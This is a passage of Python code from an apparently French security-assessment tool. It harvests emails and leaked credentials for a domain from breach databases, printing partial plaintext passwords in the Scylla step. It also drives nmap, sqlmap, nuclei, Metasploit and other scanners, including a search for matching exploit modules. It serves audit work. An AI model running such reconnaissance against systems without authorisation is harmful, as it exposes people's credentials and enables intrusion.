                        fh.write(f"{r['url']}{tag}\n  {r['title']}\n  {r['snippet'][:150]}\n\n")
            _info(b, f"  Résultats sauvegardés → {dork_path}")
        except Exception:
            pass
        _f(fl, "INFO", "breach",
           f"Dork search: {len(dork_lines)} requêtes, {len(all_results)} résultats",
           detail=f"Moteur: {engine} | {dork_path}", cvss=0.0)
        return b, fl, found, {}

    def s7_scylla():
        b, fl, found = [], [], False
        _sub(b, "7/16 · Scylla.sh (gratuit)")
        targets = known_emails[:5]
        total = 0
        if targets:
            for email in targets:
                records = _scylla_search(email)
                if records:
                    total += len(records)
                    _vuln(b, "CRITIQUE", f"Scylla: {len(records)} credential(s) pour {email}")
                    _f(fl, "CRITIQUE", "breach",
                       f"Scylla.sh: {email} dans {len(records)} breach record(s)",
                       detail="\n".join(
                           f"origin={r.get('_source',{}).get('origin','?')}"
                           f" pass={str(r.get('_source',{}).get('password','?'))[:40]}"
                           for r in records[:6]),
                       url=f"https://scylla.sh/search?q={urllib.parse.quote(email)}&size=10",
                       remediation="Révoquer, reset mdp, MFA",
                       cvss=CVSS_PRESETS["CRITIQUE_BREACH"])
                    found = True
                    for r in records[:4]:
                        src = r.get("_source", {})
                        _info(b, f"  → {src.get('email','?')}"
                                 f"  origin={src.get('origin','?')}"
                                 f"  pass={str(src.get('password','?'))[:30]}")
                time.sleep(1.0)
        else:
            records = _scylla_search(domain)
            if records:
                total = len(records)
                _vuln(b, "HAUT", f"Scylla: {len(records)} record(s) pour {domain}")
                _f(fl, "HAUT", "breach",
                   f"Scylla.sh: {domain} dans des breaches ({len(records)} entrées)",
                   detail="\n".join(
                       f"{r.get('_source',{}).get('email','?')}"
                       f" — {r.get('_source',{}).get('origin','?')}"
                       for r in records[:8]),
                   url=f"https://scylla.sh/search?q={urllib.parse.quote(domain)}&size=10",
                   remediation="Identifier et notifier les comptes compromis",
                   cvss=CVSS_PRESETS["HAUT_BREACH"])
                found = True
        if not total:
            _info(b, "  Scylla.sh: aucun résultat")
        return b, fl, found, {}

    def s10_intelx():
        b, fl, found = [], [], False
        _sub(b, "10/16 · IntelligenceX phonebook")
        if not intelx_key:
            _info(b, "  [!] --intelx-key non fourni — https://intelx.io/account?tab=developer")
            return b, fl, found, {}
        selectors = _intelx_phonebook(domain, intelx_key)
        if selectors:
            ef = [s["selectorvalue"] for s in selectors if s.get("selectortype") == 1][:20]
            df = [s["selectorvalue"] for s in selectors if s.get("selectortype") == 2][:10]
            uf = [s["selectorvalue"] for s in selectors if s.get("selectortype") == 3][:10]
            _vuln(b, "HAUT", f"IntelX: {len(selectors)} sélecteur(s) pour {domain}",
                  f"{len(ef)} emails, {len(df)} domaines, {len(uf)} URLs")
            _f(fl, "HAUT", "breach", f"IntelligenceX: {len(selectors)} entrées pour {domain}",
               detail=f"Emails: {', '.join(ef[:10])}\nDomaines: {', '.join(df[:5])}\nURLs: {', '.join(uf[:5])}",
               url="https://2.intelx.io/phonebook/search",
               remediation="Analyser l'exposition complète sur intelx.io",
               cvss=CVSS_PRESETS["HAUT_BREACH"])
            found = True
            for e in ef[:8]:  _info(b, f"  → email: {e}")
            for d in df[:4]:  _info(b, f"  → domain: {d}")
        else:
            _info(b, f"  IntelX: aucun sélecteur trouvé pour {domain}")
        return b, fl, found, {}

    def s11_crtsh():
        b, fl, found = [], [], False
        _sub(b, "11/16 · crt.sh — Email harvest SSL certs (gratuit)")
        crt_emails = _crtsh_emails(domain)
        if crt_emails:
            _info(b, f"  {len(crt_emails)} email(s) dans les certificats SSL:")
            for e in crt_emails[:10]: _info(b, f"  → {e}")
            _f(fl, "INFO", "breach",
               f"crt.sh: {len(crt_emails)} email(s) dans les certificats SSL de {domain}",
               detail="\n".join(crt_emails[:15]),
               url=f"https://crt.sh/?q=%.{urllib.parse.quote(domain)}&output=json",
               remediation="Ces emails sont publics — vérifier dans HIBP/Scylla",
               cvss=0.0)
        else:
            _info(b, f"  crt.sh: aucun email @{domain} trouvé")
        return b, fl, found, {"crt_emails": crt_emails}

    def s13_leakix():
        b, fl, found = [], [], False
        _sub(b, "13/16 · LeakIX — Services exposés/leakés (gratuit)")
        results = _leakix_search(domain)
        if results:
            _vuln(b, "HAUT", f"LeakIX: {len(results)} service(s) exposé(s) pour {domain}")
            _f(fl, "HAUT", "breach",
               f"LeakIX: {len(results)} service(s) avec données exposées pour {domain}",
               detail="\n".join(
                   f"{r.get('host','?')}"
                   f" [{r.get('event_type','?')}] {r.get('summary','')[:80]}"
                   for r in results[:8]),
               url=f"https://leakix.net/search?scope=leak&q={urllib.parse.quote(domain)}&page=0",
               remediation="Corriger les configurations exposées, appliquer authentification",
               cvss=CVSS_PRESETS["HAUT_BREACH"])
            found = True
            for r in results[:5]:
                _info(b, f"  → {r.get('host','?')}  [{r.get('event_type','?')}]"
                         f"  {r.get('summary','')[:70]}")
        else:
            _info(b, f"  LeakIX: aucun service leaké trouvé pour {domain}")
        return b, fl, found, {}

    def s14_hunter():
        b, fl, found = [], [], False
        _sub(b, "14/16 · Hunter.io — Email discovery (--hunter-key)")
        if not hunter_key:
            _info(b, "  [!] --hunter-key non fourni — https://hunter.io/users/sign_up")
            return b, fl, found, {"hunter_emails": []}
        hunter_emails = _hunter_domain_search(domain, hunter_key)
        if hunter_emails:
            _info(b, f"  Hunter.io: {len(hunter_emails)} email(s) pour {domain}:")
            for e in hunter_emails[:10]:
                bar = "█" * (e["confidence"] // 20) + "░" * (5 - e["confidence"] // 20)
                _info(b, f"  → {e['email']:<40} [{e['type']:<10}] conf={e['confidence']}% {bar}")
            _f(fl, "INFO", "breach",
               f"Hunter.io: {len(hunter_emails)} email(s) professionnels pour {domain}",
               detail="\n".join(f"{e['email']} ({e['type']}, {e['confidence']}%)"
                                 for e in hunter_emails[:15]),
               url=f"https://api.hunter.io/v2/domain-search?domain={domain}",
               remediation="Ces emails peuvent être ciblés pour phishing / vérification breach",
               cvss=0.0)
        else:
            _info(b, f"  Hunter.io: aucun email trouvé pour {domain}")
        return b, fl, found, {"hunter_emails": [e["email"] for e in hunter_emails]}

    def s15_shodan():
        b, fl, found = [], [], False
        _sub(b, "15/16 · Shodan — Attack surface (--shodan-key)")
        if not shodan_key:
            _info(b, "  [!] --shodan-key non fourni — https://account.shodan.io/register")
            return b, fl, found, {}
        sdata = _shodan_domain(domain, shodan_key)
        if sdata:
            ips  = sdata.get("ips", [])
            subs = sdata.get("subdomains", [])
            _info(b, f"  IPs: {', '.join(ips[:10])}")
            _info(b, f"  Subdomaines: {', '.join(subs[:10])}")
            if ips or subs:
                _f(fl, "INFO", "breach",
                   f"Shodan: {len(ips)} IP(s), {len(subs)} sous-domaine(s) pour {domain}",
                   detail=f"IPs: {', '.join(ips[:10])}\nSubs: {', '.join(subs[:15])}",
                   url=f"https://api.shodan.io/dns/domain/{urllib.parse.quote(domain)}",
                   cvss=0.0)
        sh_hosts = _shodan_host_search(f"hostname:{domain}", shodan_key)
        if sh_hosts:
            _info(b, f"  {len(sh_hosts)} host(s) avec services exposés:")
            for h in sh_hosts:
                vtag = f" CVEs:{','.join(h['vulns'][:3])}" if h["vulns"] else ""
                _info(b, f"  → {h['ip']}:{h['port']}  {h['product']} {h['version']}{vtag}")
                if h["vulns"]:
                    _vuln(b, "CRITIQUE",
                          f"Shodan: {h['ip']}:{h['port']} — CVE(s) connues",
                          f"{h['product']} {h['version']} | {', '.join(h['vulns'])}")
                    _f(fl, "CRITIQUE", "breach",
                       f"Shodan: service vulnérable exposé {h['ip']}:{h['port']}",
                       detail=f"{h['product']} {h['version']}\nCVEs: {', '.join(h['vulns'])}",
                       url=f"{h['ip']}:{h['port']}",
                       remediation="Patcher ou retirer le service d'internet",
                       cvss=CVSS_PRESETS["CRITIQUE_BREACH"])
                    found = True
        return b, fl, found, {}

    # ── Phase 1 : domain-level (parallel) ─────────────────────────────
    phase1 = [s1_hibp, s2_paste, s3_github, s4_dehashed, s5_pwned,
              s6_dorks, s7_scylla, s10_intelx, s11_crtsh, s13_leakix,
              s14_hunter, s15_shodan]
    log_info(f"  [Phase 1/2] {len(phase1)} sources domain-level en parallèle (max 8 threads)...")

    p1 = {}
    with ThreadPoolExecutor(max_workers=8, thread_name_prefix="breach1") as pool:
        fmap = {pool.submit(fn): fn.__name__ for fn in phase1}
        for fut in as_completed(fmap):
            p1[fmap[fut]] = fut.result()

    crt_emails, hunter_emails = [], []
    found_any = False
    for fn in phase1:
        buf, findings, found_flag, extras = p1[fn.__name__]
        _flush(buf, findings)
        if found_flag: found_any = True
        crt_emails    += extras.get("crt_emails", [])
        hunter_emails += extras.get("hunter_emails", [])

    # ── Phase 2 : email-level (parallel) ──────────────────────────────
    all_emails = list(dict.fromkeys(known_emails + crt_emails + hunter_emails))[:10]
    log_info(f"  [Phase 2/2] {len(all_emails)} email(s) → 4 sources breach-email en parallèle...")

    def s8_emailrep(emails):
        b, fl, found = [], [], False
        _sub(b, "8/16 · EmailRep.io (gratuit)")
        targets = emails[:5] or [f"admin@{domain}", f"contact@{domain}"]
        for email in targets:
            rep = _emailrep_check(email)
            if rep:
                det  = rep.get("details", {})
                br   = det.get("credentials_leaked", False)
                rec  = det.get("credentials_leaked_recent", False)
                db   = det.get("data_breach", False)
                repu = rep.get("reputation", "unknown")
                refs = rep.get("references", 0)
                if br or db:
                    sev = "CRITIQUE" if rec else "HAUT"
                    _vuln(b, sev, f"EmailRep: {email} — leaked={br} recent={rec}")
                    _f(fl, sev, "breach",
                       f"EmailRep.io: {email} — credentials compromis" + (" (récent)" if rec else ""),
                       detail=f"reputation={repu} refs={refs} leaked={br} recent={rec}",
                       url=f"https://emailrep.io/{urllib.parse.quote(email)}",
                       remediation="Reset immédiat, MFA, audit connexions",
                       cvss=CVSS_PRESETS["CRITIQUE_BREACH"] if rec else CVSS_PRESETS["HAUT_BREACH"])
                    found = True
                else:
                    _info(b, f"  EmailRep {email}: reputation={repu} refs={refs} leaked={br}")
            time.sleep(1.5)
        return b, fl, found, {}

    def s9_comb(emails):
        b, fl, found = [], [], False
        _sub(b, "9/16 · ProxyNova COMB — 3.2 milliards de credentials (gratuit)")
        for email in (emails[:5] or [f"admin@{domain}"]):
            result = _proxynova_comb(email)
            count  = result.get("count", 0)
            lines  = result.get("lines", [])
            if count and lines:
                _vuln(b, "CRITIQUE", f"COMB: {email} trouvé {count}× dans le dataset")
                masked = []
                for line in lines[:6]:
                    if ":" in line:
                        lft, _, rgt = line.partition(":")
                        stars = "*" * max(len(rgt) - 2, 0)
                        masked.append(f"{lft}:{rgt[:2]}{stars}")
                    else:
                        masked.append(line[:50])
                _f(fl, "CRITIQUE", "breach",
                   f"ProxyNova COMB: {email} dans {count} credential pair(s) leakés",
                   detail="\n".join(masked),
                   url=f"https://api.proxynova.com/comb?query={urllib.parse.quote(email)}",
                   remediation="Forcer reset, MFA, auditer tous les services",
                   cvss=CVSS_PRESETS["CRITIQUE_BREACH"])
                found = True
                for m in masked[:4]: _info(b, f"  → {m}")
            else:
                _info(b, f"  COMB: {email} — non trouvé")
            time.sleep(1.2)
        return b, fl, found, {}

    def s12_leakcheck(emails):
        b, fl, found = [], [], False
        _sub(b, "12/16 · LeakCheck.io public (gratuit, ~3/jour)")
        if not emails:
            _info(b, "  LeakCheck: aucun email à vérifier"); return b, fl, found, {}
        seen = set()
        for email in emails[:5]:
            if email in seen: continue
            seen.add(email)
            lc = _leakcheck_public(email)
            if lc.get("found"):
                sources = lc.get("sources", [])
                _vuln(b, "HAUT", f"LeakCheck: {email} — {len(sources)} source(s)",
                      ", ".join(str(s) for s in sources[:6]))
                _f(fl, "HAUT", "breach",
                   f"LeakCheck.io: {email} dans {len(sources)} source(s) de breach",
                   detail=", ".join(str(s) for s in sources[:10]),
                   url=f"https://leakcheck.io/api/public?check={urllib.parse.quote(email)}",
                   remediation="Reset mot de passe, MFA",
                   cvss=CVSS_PRESETS["HAUT_BREACH"])
                found = True
            else:
                _info(b, f"  LeakCheck: {email} — non trouvé")
            time.sleep(1.5)
        return b, fl, found, {}

    def s16_breachdir(emails):
        b, fl, found = [], [], False
        _sub(b, "16/16 · BreachDirectory via RapidAPI (--rapidapi-key, 50/mois gratuit)")
        if not rapidapi_key:
            _info(b, "  [!] --rapidapi-key non fourni")
            _info(b, "      https://rapidapi.com/rohan-patra/api/breachdirectory")
            return b, fl, found, {}
        for email in (emails[:5] or [f"admin@{domain}"]):
            result = _breachdir_search(email, rapidapi_key)
            if result.get("found"):
                entries = result.get("result", [])
                _vuln(b, "CRITIQUE", f"BreachDirectory: {email} — {len(entries)} entrée(s)")
                _f(fl, "CRITIQUE", "breach",
                   f"BreachDirectory: {email} dans {len(entries)} breach(es)",
                   detail="\n".join(
                       f"sources={e.get('sources',[])} hash={e.get('hash','?')[:30]}"
                       for e in entries[:6]),
                   url=f"https://breachdirectory.p.rapidapi.com/?func=auto&term={urllib.parse.quote(email)}",
                   remediation="Reset immédiat, MFA, audit connexions",
                   cvss=CVSS_PRESETS["CRITIQUE_BREACH"])
                found = True
                for e in entries[:4]:
                    _info(b, f"  → {email}  sources={e.get('sources',[])}  hash={e.get('hash','?')[:30]}")
            else:
                _info(b, f"  BreachDirectory: {email} — non trouvé")
            time.sleep(1.0)
        return b, fl, found, {}

    phase2 = [(s8_emailrep, all_emails), (s9_comb, all_emails),
              (s12_leakcheck, all_emails), (s16_breachdir, all_emails)]

    p2 = {}
    with ThreadPoolExecutor(max_workers=4, thread_name_prefix="breach2") as pool:
        fmap2 = {pool.submit(fn, em): fn.__name__ for fn, em in phase2}
        for fut in as_completed(fmap2):
            p2[fmap2[fut]] = fut.result()

    for fn, _ in phase2:
        buf, findings, found_flag, _ = p2[fn.__name__]
        _flush(buf, findings)
        if found_flag: found_any = True

    if not found_any:
        log_info(f"  [OK] Aucune fuite automatique détectée pour {domain}")
    log_info(f"  Breach hunt terminé — {domain}")



# ══════════════════════════════════════════════════════════════════
# EXTERNAL TOOLS — nuclei / nikto / nmap / whatweb / testssl /
#                  dalfox / wpscan / wapiti / sqlmap
# ══════════════════════════════════════════════════════════════════
import shutil as _shutil
import xml.etree.ElementTree as _ET
import tempfile as _tempfile

_EXT_TOOLS_MAP = {
    "nuclei":  ["nuclei"],
    "nikto":   ["nikto"],
    "nmap":    ["nmap"],
    "whatweb": ["whatweb"],
    "testssl": ["testssl.sh", "testssl"],
    "dalfox":  ["dalfox"],
    "wpscan":  ["wpscan"],
    "wapiti":      ["wapiti3", "wapiti"],
    "sqlmap":      ["sqlmap"],
    "metasploit":  ["msfconsole"],
}

def _ext_which(name):
    """Return binary path for tool name, or None."""
    for b in _EXT_TOOLS_MAP.get(name, [name]):
        p = _shutil.which(b)
        if p:
            return p
    return None

def _ext_run(cmd, timeout=300):
    """Run subprocess, return (returncode, stdout, stderr)."""
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=timeout)
        return r.returncode, r.stdout.decode("utf-8","ignore"), r.stderr.decode("utf-8","ignore")
    except subprocess.TimeoutExpired:
        return -1, "", "timeout"
    except Exception as e:
        return -1, "", str(e)

def _sev_nuclei(s):
    return {"critical":"CRITIQUE","high":"HAUT","medium":"MOYEN",
            "low":"BAS","info":"INFO"}.get(s.lower(), "INFO")

def _sev_testssl(s):
    return {"critical":"CRITIQUE","high":"HAUT","medium":"MOYEN",
            "low":"BAS","ok":"INFO","info":"INFO"}.get(s.lower(), "INFO")

def _sev_wapiti(lvl):
    return {1:"CRITIQUE", 2:"HAUT", 3:"MOYEN"}.get(int(lvl) if str(lvl).isdigit() else 3, "MOYEN")


# ── Per-tool runners ──────────────────────────────────────────────

def _run_nuclei(target, outdir, templates=None, stealth=False):
    """nuclei — template-based vuln scanner. Returns list of Finding."""
    bin_ = _ext_which("nuclei"); findings = []
    if not bin_: return findings
    out = str(outdir / "nuclei.json")
    sev = "medium,high,critical"
    cmd = [bin_, "-u", target, "-severity", sev, "-json", "-o", out,
           "-timeout", "10", "-retries", "1", "-silent",
           "-rate-limit", "10" if stealth else "50"]
    if templates:
        cmd += ["-t", templates]
    rc, stdout, stderr = _ext_run(cmd, timeout=300)
    try:
        with open(out) as f:
            for line in f:
                line = line.strip()
                if not line: continue
                try:
                    j = json.loads(line)
                except Exception:
                    continue
                info  = j.get("info", {})
                sev_s = _sev_nuclei(info.get("severity", "info"))
                name  = info.get("name", j.get("template-id", "nuclei"))
                url   = j.get("matched-at", target)
                desc  = info.get("description", "")[:200]
                cvss  = float(info.get("classification", {}).get("cvss-score") or 0)
                findings.append(Finding(sev_s, "nuclei", f"[nuclei] {name}",
                    detail=f"URL: {url}\n{desc}",
                    url=url, cvss=cvss or CVSS_PRESETS.get(f"HAUT_XSS", 6.1),
                    remediation=info.get("remediation","Corriger selon le template nuclei")))
    except Exception:
        pass
    return findings

def _run_nikto(target, outdir):
    """nikto — classic web server scanner. Returns list of Finding."""
    bin_ = _ext_which("nikto"); findings = []
    if not bin_: return findings
    out = str(outdir / "nikto.json")
    cmd = [bin_, "-h", target, "-Format", "json", "-output", out,
           "-timeout", "10", "-nointeractive", "-maxtime", "180s"]
    _ext_run(cmd, timeout=220)
    try:
        data = json.loads(open(out).read())
        vulns = data.get("vulnerabilities", [])
        for v in vulns:
            msg = v.get("msg", "")
            url = v.get("url", target)
            osvdb = v.get("OSVDBID", "")
            findings.append(Finding("MOYEN", "nikto", f"[nikto] {msg[:80]}",
                detail=f"URL: {url}  OSVDB: {osvdb}\n{msg}",
                url=url, cvss=CVSS_PRESETS["MOYEN_INFO"],
                remediation="Vérifier et corriger la configuration du serveur web"))
    except Exception:
        pass
    return findings

def _run_nmap(target, outdir):
    """nmap — port scan + NSE vuln scripts. Returns list of Finding."""
    bin_ = _ext_which("nmap"); findings = []
    if not bin_: return findings
    from urllib.parse import urlparse
    host = urlparse(target).hostname or target
    out  = str(outdir / "nmap.xml")
    cmd  = [bin_, "-sV", "--script", "http-vuln*,ssl-*,http-shellshock,http-php-version",
            "-p", "21,22,23,25,53,80,110,143,443,445,3306,3389,5432,6379,8080,8443,27017",
            host, "-oX", out, "--max-retries", "1", "-T3", "--host-timeout", "120s"]
    _ext_run(cmd, timeout=180)
    try:
        tree = _ET.parse(out)
        for port in tree.findall(".//port"):
            state = port.find("state")
            if state is None or state.get("state") != "open":
                continue
            portid = port.get("portid", "?")
            svc    = port.find("service")
            svc_n  = svc.get("name","") if svc is not None else ""
            svc_v  = (svc.get("version","") if svc is not None else "")[:40]
            for script in port.findall("script"):
                sid    = script.get("id","")
                output = script.get("output","")[:300]
                if not output.strip() or "ERROR" in output: continue
                sev = "HAUT" if "vuln" in sid else "INFO"
                findings.append(Finding(sev, "nmap",
                    f"[nmap] {sid} port {portid}/{svc_n}",
                    detail=f"Port {portid} {svc_n} {svc_v}\n{output}",
                    url=f"{host}:{portid}",
                    cvss=CVSS_PRESETS["HAUT_LFI"] if sev=="HAUT" else 0.0,
                    remediation="Patcher le service ou restreindre l'accès réseau"))
    except Exception:
        pass
    return findings

def _run_whatweb(target, outdir):
    """whatweb — technology fingerprinting. Returns list of Finding."""
    bin_ = _ext_which("whatweb"); findings = []
    if not bin_: return findings
    out = str(outdir / "whatweb.json")
    cmd = [bin_, "-a", "3", target, f"--log-json={out}", "--no-errors", "--quiet"]
    _ext_run(cmd, timeout=60)
    try:
        raw = open(out).read().strip()
        data = json.loads(raw if raw.startswith("[") else f"[{raw}]")
        for entry in data:
            plugins = entry.get("plugins", {})
            techs = []
            for name, vals in plugins.items():
                ver = vals.get("version", [])
                techs.append(f"{name} {ver[0] if ver else ''}".strip())
            if techs:
                findings.append(Finding("INFO", "recon",
                    f"[whatweb] {len(techs)} technologie(s) détectée(s)",
                    detail="\n".join(techs[:30]),
                    url=target,
                    remediation="Masquer les versions dans les headers/réponses"))
    except Exception:
        pass
    return findings

def _run_testssl(target, outdir):
    """testssl.sh — SSL/TLS analysis. Returns list of Finding."""
    bin_ = _ext_which("testssl"); findings = []
    if not bin_: return findings
    out = str(outdir / "testssl.json")
    cmd = [bin_, "--jsonfile", out, "--quiet", "--nodns", "--warnings", "batch", target]
    _ext_run(cmd, timeout=180)
    try:
        data = json.loads(open(out).read())
        for item in data:
            sev_raw = item.get("severity","INFO")
            sev     = _sev_testssl(sev_raw)
            if sev == "INFO": continue
            findings.append(Finding(sev, "ssl",
                f"[testssl] {item.get('id','?')}: {item.get('finding','')[:80]}",
                detail=item.get("finding","")[:300],
                url=target, cvss=CVSS_PRESETS.get(f"HAUT_LFI", 7.5) if sev=="HAUT" else CVSS_PRESETS["MOYEN_INFO"],
                remediation="Corriger la configuration SSL/TLS"))
    except Exception:
        pass
    return findings

def _run_dalfox(target, outdir):
    """dalfox — XSS scanner. Returns list of Finding."""
    bin_ = _ext_which("dalfox"); findings = []
    if not bin_: return findings
    out = str(outdir / "dalfox.json")
    cmd = [bin_, "url", target, "--silence", "--output", out,
           "--format", "json", "--timeout", "10", "--delay", "100"]
    _ext_run(cmd, timeout=180)
    try:
        for line in open(out):
            line = line.strip()
            if not line: continue
            j = json.loads(line)
            url   = j.get("data","")
            ptype = j.get("type","xss")
            findings.append(Finding("HAUT", "xss",
                f"[dalfox] XSS {ptype} confirmé",
                detail=f"Payload: {url[:300]}",
                url=url, cvss=CVSS_PRESETS["HAUT_XSS"],
                remediation="Encoder les sorties HTML, implémenter CSP"))
    except Exception:
        pass
    return findings

def _run_wpscan(target, outdir, wpscan_token=None):
    """wpscan — WordPress scanner. Returns list of Finding."""
    bin_ = _ext_which("wpscan"); findings = []
    if not bin_: return findings
    out = str(outdir / "wpscan.json")
    cmd = [bin_, "--url", target, "--format", "json", "--output", out,
           "--no-banner", "--disable-tls-checks", "--max-threads", "5"]
    if wpscan_token:
        cmd += ["--api-token", wpscan_token]
    rc, _, _ = _ext_run(cmd, timeout=180)
    try:
        data = json.loads(open(out).read())
        # Version
        wp = data.get("version", {})
        if wp.get("number"):
            findings.append(Finding("INFO", "recon",
                f"[wpscan] WordPress {wp['number']}",
                detail=f"Version: {wp['number']} — {', '.join(wp.get('vulnerabilities',[])[:3])}",
                url=target))
        # Plugins
        for plugin, pdata in data.get("plugins", {}).items():
            for vuln in pdata.get("vulnerabilities", [])[:3]:
                sev = "CRITIQUE" if vuln.get("cvss","").startswith("9") else "HAUT"
                findings.append(Finding(sev, "cve",
                    f"[wpscan] Plugin {plugin} — {vuln.get('title','?')[:60]}",
                    detail=vuln.get("references","")[:200],
                    url=target,
                    cvss=float(vuln.get("cvss_score",7.5) or 7.5),
                    remediation=f"Mettre à jour le plugin {plugin}"))
        # Themes
        for theme, tdata in data.get("themes", {}).items():
            for vuln in tdata.get("vulnerabilities", [])[:2]:
                findings.append(Finding("HAUT", "cve",
                    f"[wpscan] Thème {theme} — {vuln.get('title','?')[:60]}",
                    detail=vuln.get("references","")[:200],
                    url=target,
                    cvss=7.5, remediation=f"Mettre à jour le thème {theme}"))
    except Exception:
        pass
    return findings

def _run_wapiti(target, outdir):
    """wapiti — web application vulnerability scanner. Returns list of Finding."""
    bin_ = _ext_which("wapiti"); findings = []
    if not bin_: return findings
    out = str(outdir / "wapiti")
    cmd = [bin_, "-u", target, "-f", "json", "-o", out,
           "--max-depth", "3", "--max-files-per-dir", "20",
           "--timeout", "10", "--max-scan-time", "180",
           "--no-bugreport", "-q"]
    _ext_run(cmd, timeout=220)
    try:
        rpt_file = Path(out) / "report.json"
        if not rpt_file.exists():
            for f in Path(out).glob("*.json"):
                rpt_file = f; break
        data = json.loads(rpt_file.read_text())
        for category, issues in data.get("vulnerabilities", {}).items():
            for issue in (issues if isinstance(issues, list) else []):
                lvl = issue.get("level", 2)
                sev = _sev_wapiti(lvl)
                findings.append(Finding(sev, "wapiti",
                    f"[wapiti] {category}: {issue.get('info','')[:70]}",
                    detail=f"URL: {issue.get('path','?')}\n{issue.get('info','')[:200]}",
                    url=issue.get("path", target),
                    cvss=CVSS_PRESETS["HAUT_XSS"] if sev=="HAUT" else CVSS_PRESETS["MOYEN_INFO"],
                    remediation=issue.get("solution","Corriger la vulnérabilité")))
    except Exception:
        pass
    return findings

def _run_sqlmap(target, outdir):
    """sqlmap — SQL injection scanner. Returns list of Finding."""
    bin_ = _ext_which("sqlmap"); findings = []
    if not bin_: return findings
    out = str(outdir / "sqlmap")
    os.makedirs(out, exist_ok=True)
    cmd = [bin_, "-u", target, "--batch", "--level", "2", "--risk", "1",
           "--output-dir", out, "--timeout", "10", "--retries", "1",
           "--forms", "--crawl", "2", "--threads", "3", "--quiet"]
    rc, stdout, stderr = _ext_run(cmd, timeout=240)
    # sqlmap outputs to text — scan for "injectable" / "parameter" lines
    vuln_lines = [l for l in stdout.splitlines()
                  if any(k in l.lower() for k in ("injectable","parameter","payload","retrieved"))]
    if vuln_lines:
        findings.append(Finding("CRITIQUE", "sqli",
            f"[sqlmap] SQLi détecté sur {target}",
            detail="\n".join(vuln_lines[:10]),
            url=target, cvss=CVSS_PRESETS["CRITIQUE_SQLI"],
            remediation="Utiliser des requêtes préparées / ORM, valider les entrées"))
    elif rc != 0:
        # Avant : un sqlmap planté/timeout sans trace ("pas vulnérable" et "a échoué" étaient
        # indiscernables, cf. rapport d'analyse — exploits/sqlmap/ toujours vide sans explication).
        log_warn(f"sqlmap sur {target} : code retour {rc}" + (f" — {stderr.strip()[:200]}" if stderr.strip() else ""))
    return findings


def _run_msf(target, outdir, state):
    """Metasploit — auxiliary scanners adaptés à la cible + CVE module search."""
    bin_ = _ext_which("metasploit"); findings = []
    if not bin_: return findings
    _ANSI = re.compile(r'\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])')
    from urllib.parse import urlparse
    parsed = urlparse(target)
    host   = parsed.hostname or target
    ssl    = parsed.scheme == "https"
    port   = parsed.port or (443 if ssl else 80)
    outdir = Path(outdir) if not isinstance(outdir, Path) else outdir
    open_p = {int(e["port"]) for e in getattr(state, "open_ports", [])
              if isinstance(e, dict) and "port" in e}

    # Phase 1 — resource script avec les auxiliary scanners pertinents
    rc = []
    def _mod(mod, extra=None):
        rc.extend([f"use {mod}", f"set RHOSTS {host}", "set THREADS 5"])
        if extra:
            rc.extend(extra)
        rc.extend(["run", ""])

    _mod("auxiliary/scanner/http/http_version",
         [f"set RPORT {port}", f"set SSL {str(ssl).lower()}"])
    _mod("auxiliary/scanner/http/http_header",
         [f"set RPORT {port}", f"set SSL {str(ssl).lower()}"])
    _mod("auxiliary/scanner/http/options",
         [f"set RPORT {port}", f"set SSL {str(ssl).lower()}"])
    if ssl:
        _mod("auxiliary/scanner/http/ssl", [f"set RPORT {port}"])
    if 22 in open_p:
        _mod("auxiliary/scanner/ssh/ssh_version",          ["set RPORT 22"])
    if 21 in open_p:
        _mod("auxiliary/scanner/ftp/anonymous",            ["set RPORT 21"])
    if 3306 in open_p:
        _mod("auxiliary/scanner/mysql/mysql_version",      ["set RPORT 3306"])
    if 5432 in open_p:
        _mod("auxiliary/scanner/postgres/postgres_version",["set RPORT 5432"])
    if 6379 in open_p:
        _mod("auxiliary/scanner/redis/redis_server",       ["set RPORT 6379"])
    if 27017 in open_p:
        _mod("auxiliary/scanner/mongodb/mongodb_login",    ["set RPORT 27017"])
    if 445 in open_p:
        _mod("auxiliary/scanner/smb/smb_ms17_010")
        _mod("auxiliary/scanner/smb/smb2")
    rc.append("exit")

    rc_file = outdir / "msf.rc"
    rc_file.write_text("\n".join(rc))
    _, stdout, _ = _ext_run([bin_, "-q", "-r", str(rc_file)], timeout=600)
    (outdir / "msf_aux.txt").write_text(stdout)

    for line in stdout.splitlines():
        clean = _ANSI.sub("", line).strip()
        if not clean.startswith("[+]"):
            continue
        msg = clean[3:].strip()
        sev = "HAUT" if any(k in msg.lower() for k in
                             ("vuln","exploit","rce","execut","overflow","inject")) \
              else "MOYEN"
        findings.append(Finding(sev, "metasploit",
            f"[msf] {msg[:100]}",
            detail=msg, url=f"{host}:{port}",
            cvss=CVSS_PRESETS["HAUT_CMDI"] if sev == "HAUT" else CVSS_PRESETS["MOYEN_INFO"],
            remediation="Corriger la vulnérabilité détectée par Metasploit"))

    # Phase 2 — recherche de modules exploit pour les CVEs trouvés
    cve_ids = list(dict.fromkeys(
        m.upper()
        for f in getattr(state, "findings", [])
        for m in re.findall(r"CVE-\d{4}-\d+",
                            (f.title or "") + " " + (f.detail or ""), re.I)
    ))[:10]

    if cve_ids:
        cmds = "; ".join(
            f'search cve:{c.replace("CVE-", "")} type:exploit'
            for c in cve_ids
        ) + "; exit"
        _, search_out, _ = _ext_run([bin_, "-q", "-x", cmds], timeout=180)
        (outdir / "msf_cve_search.txt").write_text(search_out)

        for line in search_out.splitlines():
            clean = _ANSI.sub("", line).strip()
            m = re.match(r"\s*\d+\s+(exploit/\S+)\s+\S+\s+(\w+)\s+\S+\s+(.*)", clean)
            if not m:
                continue
            mod_path, rank, desc = m.group(1), m.group(2), m.group(3)
            findings.append(Finding("HAUT", "metasploit",
                f"[msf] Module exploit disponible: {mod_path}",
                detail=f"Module: {mod_path}  Rank: {rank}\n{desc.strip()[:200]}",
                url=target, cvss=CVSS_PRESETS["HAUT_LFI"],
                remediation=f"Appliquer les patches. Module MSF: {mod_path}"))

    return findings


def mod_external_tools(state, http, tor,
                        selected=None, nuclei_templates=None,
                        wpscan_token=None, stealth=False):
    """
    MODULE TOOLS — Intégration outils externes (parallèle) :
      nuclei · nikto · nmap · whatweb · testssl · dalfox · wpscan · wapiti · sqlmap · metasploit
    Seuls les outils installés sont exécutés.
    """
    log_section("MODULE TOOLS — External Security Scanners")
    target  = state.base_url
    outdir  = Path(state.output_dir) / "ext_tools"
    outdir.mkdir(parents=True, exist_ok=True)

    all_tools = list(_EXT_TOOLS_MAP.keys())
    wanted    = [t.strip() for t in selected.split(",")] if selected else all_tools
